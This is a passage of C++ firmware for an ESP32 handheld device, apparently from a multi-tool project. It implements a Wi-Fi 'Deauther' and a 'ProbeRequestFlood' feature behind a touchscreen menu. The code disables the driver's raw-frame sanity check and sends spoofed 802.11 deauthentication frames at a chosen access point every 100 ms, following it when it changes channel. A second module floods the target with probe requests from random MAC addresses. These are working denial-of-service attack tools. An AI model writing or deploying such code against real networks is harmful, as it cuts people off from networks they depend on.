           i + 1, ssid, (ap_list[i].primary >= 32 ? "5G" : "2.4G"), ap_list[i].rssi, ap_list[i].primary, enc);

  tft.fillRect(0, y, SCREEN_WIDTH, LIST_ROW_H, TFT_BLACK);
  tft.setCursor(2, y);
  tft.setTextColor(isSel ? ORANGE : FEATURE_BG);
  tft.print(isSel ? ">" : " ");
  tft.setCursor(10, y);
  tft.setTextColor(isSel ? ORANGE : (ap_list[i].authmode == WIFI_AUTH_OPEN ? ORANGE : WHITE));
  tft.println(buf);
}

static void deautherOpenTarget(int index) {
  if (index < 0 || index >= network_count) {
    return;
  }
  currentIndex = index;
  selected_ap_index = index;
  selectedAp = ap_list[index];
  selectedChannel = ap_list[index].primary;
  drawAttackScreen();
}

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    return 0;
}

void wsl_bypasser_send_raw_frame(const uint8_t *frame_buffer, int size) {
    esp_err_t res = esp_wifi_80211_tx(WIFI_IF_AP, frame_buffer, size, false);
    packet_count++;
    if (res == ESP_OK) {
        success_count++;
        consecutive_failures = 0;
    } else {
        consecutive_failures++;

    }
}

void wsl_bypasser_send_deauth_frame(const wifi_ap_record_t *ap_record, uint8_t chan) {
    esp_wifi_set_channel(chan, WIFI_SECOND_CHAN_NONE);
    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
    memcpy(&deauth_frame[10], ap_record->bssid, 6);
    memcpy(&deauth_frame[16], ap_record->bssid, 6);
    deauth_frame[24] = 7; deauth_frame[25] = 0; // Mark 1.31 was [26] OOB

    wsl_bypasser_send_raw_frame(deauth_frame, sizeof(deauth_frame));
}

int compare_ap(const void *a, const void *b) {
    wifi_ap_record_t *ap1 = (wifi_ap_record_t *)a;
    wifi_ap_record_t *ap2 = (wifi_ap_record_t *)b;
    return ap2->rssi - ap1->rssi;
}

void drawButton(int x, int y, int w, int h, const char* label, bool highlight, bool disabled) {

    FeatureUI::ButtonStyle style = highlight ? FeatureUI::ButtonStyle::Primary
                                             : FeatureUI::ButtonStyle::Secondary;
    FeatureUI::drawButtonRect(x, y, w, h, label, style, false, disabled);
}

void drawTabBar(const char* leftButton, bool leftDisabled, const char* prevButton, bool prevDisabled, const char* nextButton, bool nextDisabled) {
    if (featureHasTouchNavBar()) {
        deautherUpdateNavLabels(selected_ap_index >= 0);
        return;
    }

    tft.fillRect(0, 304, SCREEN_WIDTH, 16, FEATURE_BG);

    if (leftButton && leftButton[0]) {
        drawButton(0, 304, 57, 16, leftButton, false, leftDisabled);
    }

    if (prevButton && prevButton[0]) {
        drawButton(117, 304, 57, 16, prevButton, false, prevDisabled);
    }
    if (nextButton && nextButton[0]) {
        drawButton(177, 304, 57, 16, nextButton, false, nextDisabled);
    }
}

void drawScanScreen() {
    tft.drawFastHLine(0, 19, 240, UI_LINE);
    wifiClearBody(TFT_BLACK);
    tft.setTextSize(1);

    if (scanning) {
        tft.setCursor(10, 50);
        tft.setTextColor(GREEN);
        tft.println("Scanning.");
        loading(40, GREEN /* Mark 1.28: was 110x10=1.1s blocking before scan */, 0, 0, 1, true) /* Mark 1.23 animated skull, no 3s freeze */;
        tft.setCursor(10, 65);
        tft.println("Wait a moment.");
        return;
    }

    if (network_count == 0) {
        tft.setTextColor(GREEN);
        tft.setCursor(10, 50);
        tft.println("No networks found.");
        tft.setCursor(10, 65);
        tft.println("Press Rescan.");
    } else {
        const int perPage = deautherNetworksPerPage();
        if (currentIndex < 0) {
          currentIndex = 0;
        }
        if (currentIndex >= network_count) {
          currentIndex = max(0, network_count - 1);
        }
        current_page = currentIndex / max(1, perPage);

        tft.setTextColor(GREEN);
        tft.setCursor(10, LIST_HEADER_Y);
        tft.println("Networks:");

        char page_buf[20];
        snprintf(page_buf, sizeof(page_buf), "Page %d/%d",
                 current_page + 1, max(1, (network_count + perPage - 1) / perPage));
        tft.setCursor(180, LIST_HEADER_Y);
        tft.setTextColor(GREEN);
        tft.println(page_buf);

        int y = LIST_FIRST_ROW_Y;
        const int start_index = current_page * perPage;
        const int end_index = min(start_index + perPage, network_count);
        for (int i = start_index; i < end_index && y < wifiListBottomY(); i++) {
          deautherDrawApRow(i, y, i == currentIndex);
          y += LIST_ROW_H;
        }
    }

    drawTabBar("Rescan", false, "Prev", currentIndex <= 0, "Next",
               currentIndex >= network_count - 1);
}

bool scanNetworks() {
    scanning = true;
    current_page = 0;
    currentIndex = 0;
    drawScanScreen();

    network_count = WifiScan::staWifiScanSync();
    if (network_count > 50) network_count = 50; // Mark 1.31 cap AP list
    if (network_count <= 0) {
        scanning = false;
        return false;
    }

    if (ap_list) free(ap_list);
    ap_list = (wifi_ap_record_t *)malloc(network_count * sizeof(wifi_ap_record_t));
    if (!ap_list) {
        scanning = false;
        return false;
    }

    for (int i = 0; i < network_count; i++) {
        wifi_ap_record_t ap_record = {0};
        memcpy(ap_record.bssid, WiFi.BSSID(i), 6);
        strncpy((char*)ap_record.ssid, WiFi.SSID(i).c_str(), sizeof(ap_record.ssid));
        ap_record.rssi = WiFi.RSSI(i);
        ap_record.primary = WiFi.channel(i);
        ap_record.authmode = WiFi.encryptionType(i);
        ap_list[i] = ap_record;
    }

    qsort(ap_list, network_count, sizeof(wifi_ap_record_t), compare_ap);

    scanning = false;
    return true;
}

bool checkApChannel(const uint8_t *bssid, uint8_t *channel) {
    const int n = WifiScan::staWifiScanSync();
    for (int i = 0; i < n; i++) {
        if (memcmp(WiFi.BSSID(i), bssid, 6) == 0) {
            *channel = WiFi.channel(i);
            WiFi.mode(WIFI_AP);
            delay(100);
            return true;
        }
    }

    WiFi.mode(WIFI_AP);
    delay(100);
    return false;
}

void resetWifi() {
    // Mark 1.31: Arduino WiFi only (raw esp_wifi_stop/start removed)
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_OFF);
    delay(120);
    WiFi.mode(WIFI_AP);
    WiFi.softAP("Mortal-DIV", "deauth123", selectedChannel > 0 ? selectedChannel : 1);
    delay(120);
    packet_count = 0;
    success_count = 0;
    consecutive_failures = 0;
}

void drawAttackScreen() {
    tft.drawFastHLine(0, 19, 240, UI_LINE);
    wifiClearBody(TFT_BLACK);
    tft.setTextSize(1);

    char buf[64];
    tft.setTextColor(WHITE);
    snprintf(buf, sizeof(buf), "Target: %s", selectedAp.ssid);
    tft.setCursor(10, 50);
    tft.println(buf);

    snprintf(buf, sizeof(buf), "BSSID: %02X:%02X:%02X:%02X:%02X:%02X",
             selectedAp.bssid[0], selectedAp.bssid[1], selectedAp.bssid[2],
             selectedAp.bssid[3], selectedAp.bssid[4], selectedAp.bssid[5]);
    tft.setCursor(10, 70);
    tft.println(buf);

    const char* auth;
    switch (selectedAp.authmode) {
        case WIFI_AUTH_OPEN: auth = "OPEN"; break;
        case WIFI_AUTH_WPA_PSK: auth = "WPA-PSK"; break;
        case WIFI_AUTH_WPA2_PSK: auth = "WPA2-PSK"; break;
        case WIFI_AUTH_WPA_WPA2_PSK: auth = "WPA/WPA2-PSK"; break;
        default: auth = "Unknown"; break;
    }
    snprintf(buf, sizeof(buf), "Auth: %s", auth);
    tft.setCursor(10, 85);
    tft.println(buf);

    tft.setCursor(10, 100);
    tft.setTextColor(attack_running ? ORANGE : UI_DIM_TEXT);
    tft.println(attack_running ? "Status: Running" : "Status: Stopped");

    snprintf(buf, sizeof(buf), "Packets: %u", packet_count);
    tft.setCursor(10, 115);
    tft.setTextColor(WHITE);
    tft.println(buf);

    float success_rate = (packet_count > 0) ? (float)success_count / packet_count * 100 : 0;
    snprintf(buf, sizeof(buf), "Success: %.2f%%", success_rate);
    tft.setCursor(10, 130);
    tft.println(buf);

    snprintf(buf, sizeof(buf), "Heap: %u", ESP.getFreeHeap());
    tft.setCursor(10, 145);
    tft.println(buf);

    const char* buttons[] = {attack_running ? "Stop" : "Start", "Back"};
    drawTabBar(buttons[0], false, "", true, buttons[1], false);
}

static void deautherHandleNavButtons() {
    const unsigned long now = millis();
    if (now - deautherLastButtonPress < deautherDebounceTime) {
        // Keep edge state in sync while debounce is active so a held press
        // cannot fire again as soon as the window expires.
        (void)isButtonPressedEdge(BTN_LEFT);
        (void)isButtonPressedEdge(BTN_RIGHT);
        (void)isButtonPressedEdge(BTN_UP);
        (void)isButtonPressedEdge(BTN_DOWN);
        return;
    }

    if (selected_ap_index >= 0) {
        if (isButtonPressedEdge(BTN_LEFT)) {
            attack_running = !attack_running;
            if (!attack_running) {
                last_packet_time = 0;
            }
            drawAttackScreen();
            deautherLastButtonPress = now;
            return;
        }
        if (isButtonPressedEdge(BTN_RIGHT)) {
            attack_running = false;
            last_packet_time = 0;
            selected_ap_index = -1;
            drawScanScreen();
            deautherLastButtonPress = now;
            return;
        }
        return;
    }

    if (scanning) {
        return;
    }

    if (isButtonPressedEdge(BTN_LEFT)) {
        if (scanNetworks()) {
            drawScanScreen();
        }
        deautherLastButtonPress = now;
        return;
    }
    if (isButtonPressedEdge(BTN_UP) && currentIndex > 0) {
        currentIndex--;
        drawScanScreen();
        deautherLastButtonPress = now;
        return;
    }
    if (isButtonPressedEdge(BTN_DOWN) && currentIndex < network_count - 1) {
        currentIndex++;
        drawScanScreen();
        deautherLastButtonPress = now;
        return;
    }
    if (isButtonPressedEdge(BTN_RIGHT) && network_count > 0) {
        deautherOpenTarget(currentIndex);
        deautherLastButtonPress = now;
    }
}


void handleTouch() {
    int x, y;
    if (!readTouchXY(x, y)) return;

    static unsigned long lastTouchActionMs = 0;
    const unsigned long now = millis();
    if (now - lastTouchActionMs < 300) {
        return;
    }

    bool redraw = false;
    if (selected_ap_index == -1) {
        const int listMaxY = LIST_FIRST_ROW_Y + (deautherNetworksPerPage() * LIST_ROW_H);
        if (!scanning && y >= LIST_FIRST_ROW_Y && y < listMaxY && network_count > 0) {
            int index = (y - LIST_FIRST_ROW_Y) / LIST_ROW_H + (current_page * deautherNetworksPerPage());
            if (index >= 0 && index < network_count) {
                deautherOpenTarget(index);
                lastTouchActionMs = now;
            }
        } else if (!featureHasTouchNavBar() && !scanning && y >= 290 && y <= 320) {
            if (x >= 0 && x <= 57) {
                drawButton(0, 304, 57, 16, "Rescan", true, false);
                if (scanNetworks()) {
                    drawScanScreen();
                }
                lastTouchActionMs = now;
                redraw = true;
            } else if (x >= 122 && x <= 179 && currentIndex > 0) {
                drawButton(117, 304, 57, 16, "Prev", true, false);
                currentIndex--;
                drawScanScreen();
                lastTouchActionMs = now;
                redraw = true;
            } else if (x >= 183 && x <= 240 && currentIndex < network_count - 1) {
                drawButton(178, 304, 57, 16, "Next", true, false);
                currentIndex++;
                drawScanScreen();
                lastTouchActionMs = now;
                redraw = true;
            }
        }
    } else {
        if (!featureHasTouchNavBar() && y >= 290 && y <= 320) {
            if (x >= 0 && x <= 57) {
                drawButton(0, 304, 57, 16, attack_running ? "Stop" : "Start", true, false);
                attack_running = !attack_running;
                if (!attack_running) {
                    last_packet_time = 0;
                }
                drawAttackScreen();
                lastTouchActionMs = now;
                redraw = true;
            } else if (x >= 183 && x <= 240) {
                drawButton(177, 304, 57, 16, "Back", true, false);
                attack_running = false;
                last_packet_time = 0;
                selected_ap_index = -1;
                drawScanScreen();
                lastTouchActionMs = now;
                redraw = true;
            }
        }
    }

    if (redraw) {
        delay(50);
    }
}

static bool uiDrawn = false;

void runUI() {
#define SCREEN_WIDTH  240
#define SCREENHEIGHT 320
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 2

  static int iconX[ICON_NUM] = {220, 10};
  static int iconY = STATUS_BAR_Y_OFFSET;

  static const unsigned char* icons[ICON_NUM] = {
    bitmap_icon_undo,
    bitmap_icon_go_back
  };

  if (!uiDrawn) {
    tft.fillRect(0, STATUS_BAR_Y_OFFSET, SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);
    for (int i = 0; i < ICON_NUM; i++) {
      if (icons[i] != NULL) {
        tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
      }
    }
    tft.drawFastHLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SCREEN_WIDTH, UI_LINE);
    uiDrawn = true;
  }

  static unsigned long lastAnimationTime = 0;
  static int animationState = 0;
  static int activeIcon = -1;
  static unsigned long lastSpamTime = 0;

  switch (animationState) {
    case 0:
      break;

    case 1:
      if (millis() - lastAnimationTime >= 150) {
        tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
        animationState = 2;
        lastAnimationTime = millis();
      }
      break;

    case 2:
      if (millis() - lastAnimationTime >= 200) {
        animationState = 3;
        lastAnimationTime = millis();
      }
      break;

    case 3:
      switch (activeIcon) {
        case 0:
          scanNetworks();
          delay(50);
          if (scanNetworks()) {
            drawScanScreen();
           }
          animationState = 0;
          activeIcon = -1;
          break;
      }
      break;
  }

  static unsigned long lastTouchCheck = 0;
  const unsigned long touchCheckInterval = 50;

  if (millis() - lastTouchCheck >= touchCheckInterval) {
    int x, y;
    if (feature_active && readTouchXY(x, y)) {
      if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
        for (int i = 0; i < ICON_NUM; i++) {
          if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
            if (icons[i] != NULL && animationState == 0) {

              if (i == 1) {
                feature_exit_requested = true;
              } else {

                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                animationState = 1;
                activeIcon = i;
                lastAnimationTime = millis();
              }
            }
            break;
          }
        }
      }
    }
    lastTouchCheck = millis();
  }
}

void exit() { // Mark 1.31
  attack_running = false;
  if (ap_list) { free(ap_list); ap_list = nullptr; }
  network_count = 0;
  wifiRadioResetForMenu(); // includes scanDelete
  wifiFeatureLog("Deauther", "exit");
}

void deautherSetup() {
    if (!wifiHeapGuardOk("Deauther")) { feature_exit_requested = true; return; }
    pauseBackgroundRadioTasks();
    setTouchButtonInputEnabled(true);
    deautherUpdateNavLabels(false);
    featureClearContent(FEATURE_BG);

    setupTouchscreen();
    uiDrawn = false;

    float currentBatteryVoltage = readBatteryVoltage();
    drawStatusBar(currentBatteryVoltage, true);
    redrawTouchButtonBar();
    runUI();

    tft.drawFastHLine(0, 19, 240, UI_LINE);

    tft.setTextColor(GREEN, FEATURE_BG);
    tft.setTextSize(1);
    tft.setCursor(10, 50);
    tft.println("Initializing...");

    attack_running     = false;
    selected_ap_index  = -1;
    current_page       = 0;
    currentIndex       = 0;
    scanning           = false;

    if (!WifiScan::loadApListFromWifiCache(&ap_list, &network_count, compare_ap)) {
        scanNetworks();
    }

    drawScanScreen();

    drawScanScreen();
    redrawTouchButtonBar();
}

void deautherLoop() {

    if (feature_active && (isButtonPressed(BTN_SELECT) || featureExitButtonPressed())) {
        wifiRadioResetForMenu(); // Mark 1.30 teardown
    feature_exit_requested = true;
        return;
    }

    tft.drawFastHLine(0, 19, 240, UI_LINE);

    deautherHandleNavButtons();
    handleTouch();
    updateStatusBar();
    runUI();

    tft.drawFastHLine(0, 19, 240, UI_LINE);

    uint32_t current_time = millis();
    if (attack_running && selected_ap_index != -1) {
        uint32_t heap = ESP.getFreeHeap();
        if (heap < 80000) {
            attack_running = false;
            last_packet_time = 0;
            drawAttackScreen();
            delay(3000);
            return;
        }

        if (consecutive_failures > 10) {
            resetWifi();
            last_packet_time = 0;
            delay(3000);
            return;
        }

        if (current_time - last_packet_time >= 100 && attack_running) {
            wsl_bypasser_send_deauth_frame(&selectedAp, selectedChannel);
            last_packet_time = current_time;
        }
    }

    static uint32_t last_channel_check = 0;
    if (attack_running && current_time - last_channel_check > 15000) {
        uint8_t new_channel;
        if (checkApChannel(selectedAp.bssid, &new_channel)) {
            if (new_channel != selectedChannel) {
                selectedChannel = new_channel;
                wifi_config_t ap_config = {0};
                strncpy((char*)ap_config.ap.ssid, "Mortal-DIV", sizeof(ap_config.ap.ssid));
                ap_config.ap.ssid_len = strlen("Mortal-DIV");
                strncpy((char*)ap_config.ap.password, "deauth123", sizeof(ap_config.ap.password));
                ap_config.ap.authmode = WIFI_AUTH_WPA2_PSK;
                ap_config.ap.ssid_hidden = 0;
                ap_config.ap.max_connection = 4;
                ap_config.ap.beacon_interval = 100;
                ap_config.ap.channel = selectedChannel;
                { esp_err_t _e = esp_wifi_set_config(WIFI_IF_AP, &ap_config); if (_e != ESP_OK) Serial.printf("[wifi] set_config AP failed: %s\n", esp_err_to_name(_e)); } // Mark 1.31 was ESP_ERROR_CHECK=abort

            }
        }
        last_channel_check = current_time;
    }

    static uint32_t last_status_time = 0;
    if (attack_running && current_time - last_status_time > 2000) {
        drawAttackScreen();
        last_status_time = current_time;
      }
  }
}

namespace ProbeRequestFlood {

#define SCREEN_WIDTH  240
#define SCREEN_HEIGHT 320

// Larger row height = easier touch selection.
static constexpr int LIST_HEADER_Y = 50;
static constexpr int LIST_FIRST_ROW_Y = LIST_HEADER_Y + 20;
static constexpr int LIST_ROW_H = 34;

static unsigned long probeLastButtonPress = 0;
static const unsigned long probeDebounceTime = 200;

static int probeNetworksPerPage() {
  return max(1, (wifiListBottomY() - LIST_FIRST_ROW_Y) / LIST_ROW_H);
}

static void probeUpdateNavLabels(bool onAttackScreen);
void drawScanScreen();
void drawAttackScreen();

static uint8_t probe_frame[128];
static const uint8_t probe_rates[8] = {0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c};

uint32_t packet_count = 0;
uint32_t success_count = 0;
uint32_t consecutive_failures = 0;
bool attack_running = false;
wifi_ap_record_t selectedAp;
uint8_t selectedChannel;
int selected_ap_index = -1;
int network_count = 0;
wifi_ap_record_t *ap_list = nullptr;
bool scanning = false;
uint32_t last_packet_time = 0;
int current_page = 0;
int currentIndex = 0;

static void probeUpdateNavLabels(bool onAttackScreen) {
  if (!featureHasTouchNavBar()) {
    return;
  }
  if (onAttackScreen) {
    setTouchNavLabels(attack_running ? "Stop" : "Start", nullptr, "Exit", nullptr, "Back");
  } else {
    setTouchNavLabels("Rescan", "Next", "Exit", "Prev", "View");
  }
  redrawTouchButtonBar();
}

static void probeDrawApRow(int i, int y, bool isSel) {
  char buf[64];
  char ssid[16];
  strncpy(ssid, (char*)ap_list[i].ssid, 11);
  ssid[11] = '\0';
  if (strlen((char*)ap_list[i].ssid) > 11) {
    strcat(ssid, "...");
  }
  const char* enc = ap_list[i].authmode == WIFI_AUTH_OPEN ? "OPEN" : "WPA2";
  snprintf(buf, sizeof(buf), "%02d:%-11s %s %3d Ch%d %s",
           i + 1, ssid, (ap_list[i].primary >= 32 ? "5G" : "2.4G"), ap_list[i].rssi, ap_list[i].primary, enc);

  tft.fillRect(0, y, SCREEN_WIDTH, LIST_ROW_H, TFT_BLACK);
  tft.setCursor(2, y);
  tft.setTextColor(isSel ? ORANGE : FEATURE_BG);
  tft.print(isSel ? ">" : " ");
  tft.setCursor(10, y);
  tft.setTextColor(isSel ? ORANGE : (ap_list[i].authmode == WIFI_AUTH_OPEN ? ORANGE : WHITE));
  tft.println(buf);
}

static void probeOpenTarget(int index) {
  if (index < 0 || index >= network_count) {
    return;
  }
  currentIndex = index;
  selected_ap_index = index;
  selectedAp = ap_list[index];
  selectedChannel = ap_list[index].primary;
  drawAttackScreen();
}

static bool uiDrawn = false;

static uint8_t ssidLength(const wifi_ap_record_t *ap) {
    uint8_t len = 0;
    while (len < sizeof(ap->ssid) && ap->ssid[len] != '\0') {
        len++;
    }
    return len;
}

static void makeRandomMac(uint8_t *mac) {
    for (int i = 0; i < 6; i++) {
        mac[i] = (uint8_t)random(256);
    }
    mac[0] = (mac[0] & 0xFE) | 0x02;
}

static uint16_t buildProbeFrame(const wifi_ap_record_t *ap, uint8_t channel, const uint8_t *srcMac) {
    uint16_t pos = 0;

    probe_frame[pos++] = 0x40;
    probe_frame[pos++] = 0x00;
    probe_frame[pos++] = 0x00;
    probe_frame[pos++] = 0x00;

    memset(&probe_frame[pos], 0xFF, 6);
    pos += 6;
    memcpy(&probe_frame[pos], srcMac, 6);
    pos += 6;
    memset(&probe_frame[pos], 0xFF, 6);
    pos += 6;
    probe_frame[pos++] = 0x00;
    probe_frame[pos++] = 0x00;

    uint8_t ssid_len = ssidLength(ap);
    probe_frame[pos++] = 0x00;
    probe_frame[pos++] = ssid_len;
    if (ssid_len > 0) {
        memcpy(&probe_frame[pos], ap->ssid, ssid_len);
        pos += ssid_len;
    }

    probe_frame[pos++] = 0x01;
    probe_frame[pos++] = sizeof(probe_rates);
    memcpy(&probe_frame[pos], probe_rates, sizeof(probe_rates));
    pos += sizeof(probe_rates);

    probe_frame[pos++] = 0x03;
    probe_frame[pos++] = 0x01;
    probe_frame[pos++] = channel;

    return pos;
}

static void sendProbeFrame() {
    uint8_t srcMac[6];
    makeRandomMac(srcMac);

    esp_wifi_set_channel(selectedChannel, WIFI_SECOND_CHAN_NONE);
    uint16_t frame_len = buildProbeFrame(&selectedAp, selectedChannel, srcMac);

    esp_err_t res = esp_wifi_80211_tx(WIFI_IF_AP, probe_frame, frame_len, false);
    packet_count++;
    if (res == ESP_OK) {
        success_count++;
        consecutive_failures = 0;
    } else {
        consecutive_failures++;
    }
}

int compare_ap(const void *a, const void *b) {
    wifi_ap_record_t *ap1 = (wifi_ap_record_t *)a;
    wifi_ap_record_t *ap2 = (wifi_ap_record_t *)b;
    return ap2->rssi - ap1->rssi;
}

void drawButton(int x, int y, int w, int h, const char* label, bool highlight, bool disabled) {

    FeatureUI::ButtonStyle style = highlight ? FeatureUI::ButtonStyle::Primary
                                             : FeatureUI::ButtonStyle::Secondary;
    FeatureUI::drawButtonRect(x, y, w, h, label, style, false, disabled);
}

void drawTabBar(const char* leftButton, bool leftDisabled, const char* prevButton, bool prevDisabled, const char* nextButton, bool nextDisabled) {
    if (featureHasTouchNavBar()) {
        probeUpdateNavLabels(selected_ap_index >= 0);
        return;
    }

    tft.fillRect(0, 304, SCREEN_WIDTH, 16, FEATURE_BG);

    if (leftButton && leftButton[0]) {
        drawButton(0, 304, 57, 16, leftButton, false, leftDisabled);
    }

    if (prevButton && prevButton[0]) {
        drawButton(117, 304, 57, 16, prevButton, false, prevDisabled);
    }
    if (nextButton && nextButton[0]) {
        drawButton(177, 304, 57, 16, nextButton, false, nextDisabled);
    }
}

void drawScanScreen() {
    tft.drawFastHLine(0, 19, 240, UI_LINE);
    wifiClearBody(TFT_BLACK);
    tft.setTextSize(1);

    if (scanning) {
        tft.setCursor(10, 50);
        tft.setTextColor(GREEN);
        tft.println("Scanning.");
        loading(40, GREEN /* Mark 1.28: was 110x10=1.1s blocking before scan */, 0, 0, 1, true) /* Mark 1.23 animated skull, no 3s freeze */;
        tft.setCursor(10, 65);
        tft.println("Wait a moment.");
        return;
    }

    if (network_count == 0) {
        tft.setTextColor(GREEN);
        tft.setCursor(10, 50);
        tft.println("No networks found.");
        tft.setCursor(10, 65);
        tft.println("Press Rescan.");
    } else {
        const int perPage = probeNetworksPerPage();
        if (currentIndex < 0) {
          currentIndex = 0;
        }
        if (currentIndex >= network_count) {
          currentIndex = max(0, network_count - 1);
        }
        current_page = currentIndex / max(1, perPage);

        tft.setTextColor(GREEN);
        tft.setCursor(10, LIST_HEADER_Y);
        tft.println("Networks:");

        char page_buf[20];
        snprintf(page_buf, sizeof(page_buf), "Page %d/%d",
                 current_page + 1, max(1, (network_count + perPage - 1) / perPage));
        tft.setCursor(180, LIST_HEADER_Y);
        tft.setTextColor(GREEN);
        tft.println(page_buf);

        int y = LIST_FIRST_ROW_Y;
        const int start_index = current_page * perPage;
        const int end_index = min(start_index + perPage, network_count);
        for (int i = start_index; i < end_index && y < wifiListBottomY(); i++) {
          probeDrawApRow(i, y, i == currentIndex);
          y += LIST_ROW_H;
        }
    }

    drawTabBar("Rescan", false, "Prev", currentIndex <= 0, "Next",
               currentIndex >= network_count - 1);
}

bool scanNetworks() {
    scanning = true;
    current_page = 0;
    currentIndex = 0;
    drawScanScreen();

    network_count = WifiScan::staWifiScanSync();
    if (network_count > 50) network_count = 50; // Mark 1.31 cap AP list
    if (network_count <= 0) {
        scanning = false;
        return false;
    }

    if (ap_list) free(ap_list);
    ap_list = (wifi_ap_record_t *)malloc(network_count * sizeof(wifi_ap_record_t));
    if (!ap_list) {
        scanning = false;
        return false;
    }

    for (int i = 0; i < network_count; i++) {
        wifi_ap_record_t ap_record = {0};
        memcpy(ap_record.bssid, WiFi.BSSID(i), 6);
        strncpy((char*)ap_record.ssid, WiFi.SSID(i).c_str(), sizeof(ap_record.ssid));
        ap_record.rssi = WiFi.RSSI(i);
        ap_record.primary = WiFi.channel(i);
        ap_record.authmode = WiFi.encryptionType(i);
        ap_list[i] = ap_record;
    }

    qsort(ap_list, network_count, sizeof(wifi_ap_record_t), compare_ap);

    scanning = false;
    return true;
}

bool checkApChannel(const uint8_t *bssid, uint8_t *channel) {
    const int n = WifiScan::staWifiScanSync();
    for (int i = 0; i < n; i++) {
        if (memcmp(WiFi.BSSID(i), bssid, 6) == 0) {
            *channel = WiFi.channel(i);
            WiFi.mode(WIFI_AP);
            delay(100);
            return true;
        }
    }

    WiFi.mode(WIFI_AP);
    delay(100);
    return false;
}

void resetWifi() {
    // Mark 1.31: Arduino WiFi only (raw esp_wifi_stop/start removed)
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_OFF);
    delay(120);
    WiFi.mode(WIFI_AP);
    WiFi.softAP("Mortal-DIV", "deauth123", selectedChannel > 0 ? selectedChannel : 1);
    delay(120);
    packet_count = 0;
    success_count = 0;
    consecutive_failures = 0;
}

void drawAttackScreen() {
    tft.drawFastHLine(0, 19, 240, UI_LINE);
    wifiClearBody(TFT_BLACK);
    tft.setTextSize(1);

    char buf[64];
    tft.setTextColor(WHITE);
    snprintf(buf, sizeof(buf), "Target: %s", selectedAp.ssid);
    tft.setCursor(10, 50);
    tft.println(buf);

    snprintf(buf, sizeof(buf), "BSSID: %02X:%02X:%02X:%02X:%02X:%02X",
             selectedAp.bssid[0], selectedAp.bssid[1], selectedAp.bssid[2],
             selectedAp.bssid[3], selectedAp.bssid[4], selectedAp.bssid[5]);
    tft.setCursor(10, 70);
    tft.println(buf);

    const char* auth;
    switch (selectedAp.authmode) {
        case WIFI_AUTH_OPEN: auth = "OPEN"; break;
        case WIFI_AUTH_WPA_PSK: auth = "WPA-PSK"; break;
        case WIFI_AUTH_WPA2_PSK: auth = "WPA2-PSK"; break;
        case WIFI_AUTH_WPA_WPA2_PSK: auth = "WPA/WPA2-PSK"; break;
        default: auth = "Unknown"; break;
    }
    snprintf(buf, sizeof(buf), "Auth: %s", auth);
    tft.setCursor(10, 85);
    tft.println(buf);

    tft.setCursor(10, 100);
    tft.setTextColor(attack_running ? ORANGE : UI_DIM_TEXT);
    tft.println(attack_running ? "Status: Running" : "Status: Stopped");

    snprintf(buf, sizeof(buf), "Packets: %u", packet_count);
    tft.setCursor(10, 115);
    tft.setTextColor(WHITE);
    tft.println(buf);

    float success_rate = (packet_count > 0) ? (float)success_count / packet_count * 100 : 0;
    snprintf(buf, sizeof(buf), "Success: %.2f%%", success_rate);
    tft.setCursor(10, 130);
    tft.println(buf);

    snprintf(buf, sizeof(buf), "Heap: %u", ESP.getFreeHeap());
    tft.setCursor(10, 145);
    tft.println(buf);

    const char* buttons[] = {attack_running ? "Stop" : "Start", "Back"};
    drawTabBar(buttons[0], false, "", true, buttons[1], false);
}

static void probeHandleNavButtons() {
    const unsigned long now = millis();
    if (now - probeLastButtonPress < probeDebounceTime) {
        // Keep edge state in sync while debounce is active so a held press
        // cannot fire again as soon as the window expires.
        (void)isButtonPressedEdge(BTN_LEFT);
        (void)isButtonPressedEdge(BTN_RIGHT);
        (void)isButtonPressedEdge(BTN_UP);
        (void)isButtonPressedEdge(BTN_DOWN);
        return;
    }

    if (selected_ap_index >= 0) {
        if (isButtonPressedEdge(BTN_LEFT)) {
            attack_running = !attack_running;
            if (!attack_running) {
                last_packet_time = 0;
            }
            drawAttackScreen();
            probeLastButtonPress = now;
            return;
        }
        if (isButtonPressedEdge(BTN_RIGHT)) {
            attack_running = false;
            last_packet_time = 0;
            selected_ap_index = -1;
            drawScanScreen();
            probeLastButtonPress = now;
            return;
        }
        return;
    }

    if (scanning) {
        return;
    }

    if (isButtonPressedEdge(BTN_LEFT)) {
        if (scanNetworks()) {
            drawScanScreen();
        }
        probeLastButtonPress = now;
        return;
    }
    if (isButtonPressedEdge(BTN_UP) && currentIndex > 0) {
        currentIndex--;
        drawScanScreen();
        probeLastButtonPress = now;
        return;
    }
    if (isButtonPressedEdge(BTN_DOWN) && currentIndex < network_count - 1) {
        currentIndex++;
        drawScanScreen();
        probeLastButtonPress = now;
        return;
    }
    if (isButtonPressedEdge(BTN_RIGHT) && network_count > 0) {
        probeOpenTarget(currentIndex);
        probeLastButtonPress = now;
    }
}


void handleTouch() {
    int x, y;
    if (!readTouchXY(x, y)) return;

    static unsigned long lastTouchActionMs = 0;
    const unsigned long now = millis();
    if (now - lastTouchActionMs < 300) {
        return;
    }

    bool redraw = false;
    if (selected_ap_index == -1) {
        const int listMaxY = LIST_FIRST_ROW_Y + (probeNetworksPerPage() * LIST_ROW_H);
        if (!scanning && y >= LIST_FIRST_ROW_Y && y < listMaxY && network_count > 0) {
            int index = (y - LIST_FIRST_ROW_Y) / LIST_ROW_H + (current_page * probeNetworksPerPage());
            if (index >= 0 && index < network_count) {
                probeOpenTarget(index);
                lastTouchActionMs = now;
            }
        } else if (!featureHasTouchNavBar() && !scanning && y >= 290 && y <= 320) {
            if (x >= 0 && x <= 57) {
                drawButton(0, 304, 57, 16, "Rescan", true, false);
